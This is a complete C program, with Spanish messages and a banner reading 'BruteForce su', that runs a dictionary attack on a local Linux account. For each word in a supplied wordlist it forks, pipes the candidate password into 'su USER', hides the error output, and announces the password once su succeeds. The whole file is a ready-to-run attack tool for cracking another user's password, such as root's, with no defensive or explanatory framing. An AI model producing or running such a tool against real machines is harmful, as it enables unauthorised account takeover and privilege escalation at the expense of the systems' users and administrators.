#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <fcntl.h>

const char *escGreen = "\033[1;32m",
	*escBlue = "\033[1;34m",
	*escReset = "\033[0m";

void mostrarAyuda(const char *progname) {
	printf("Uso: %s USUARIO DICCIONARIO\n"
		"Se deben especificar tanto el nombre de usuario como "
		"el archivo de diccionario.\n", progname);
	exit(1);
}

void imprimirBanner() {
	printf("%s\n"
		"******************************\n"
		"*       BruteForce su        *\n"
		"******************************\n%s\n", escBlue, escReset);
}

int probarPass(const char *password, const char *usuario) {
	int pipefd[2];
	pid_t pid;

	if (pipe(pipefd) == -1 || (pid = fork()) == -1) {
		perror("Error en pipe o fork");
		return 0;
	}

	if (pid == 0) {
		close(pipefd[1]);

		int inerr = (dup2(pipefd[0], STDIN_FILENO) == -1),
			outerr = (dup2(open("/dev/null", O_WRONLY), STDERR_FILENO) == -1);

		if (inerr || outerr) {
			perror("Error en redirección de entrada o salida");
			exit(1);
		}

		execlp("su", "su", usuario, (char *)NULL);
		perror("execlp");
		exit(1);
	}

	close(pipefd[0]);
	write(pipefd[1], password, strlen(password));
	write(pipefd[1], "\n", 1);
	close(pipefd[1]);

	int status;
	waitpid(pid, &status, 0);
	return WIFEXITED(status) && WEXITSTATUS(status) == 0;
}

void ataqueConForks(const char *diccionario, const char *usuario) {
	FILE *file = fopen(diccionario, "r");

	if (!file) {
		perror("Error abriendo el archivo");
		exit(1);
	}

	char line[256];

	while (fgets(line, sizeof(line), file)) {
		line[strcspn(line, "\n")] = 0;

		printf("Probando contraseña: %s\n", line);

		if (probarPass(line, usuario)) {
			printf("%sContraseña encontrada para el usuario %s: %s%s\n",
				escGreen, usuario, line, escReset);
			break;
		}
	}

	fclose(file);
}

int main(int argc, char *argv[]) {
	if (argc < 3) {
		mostrarAyuda(argv[0]);
	}

	imprimirBanner();

	const char *usuario = argv[1], *diccionario = argv[2];

	ataqueConForks(diccionario, usuario);
	return 0;
}
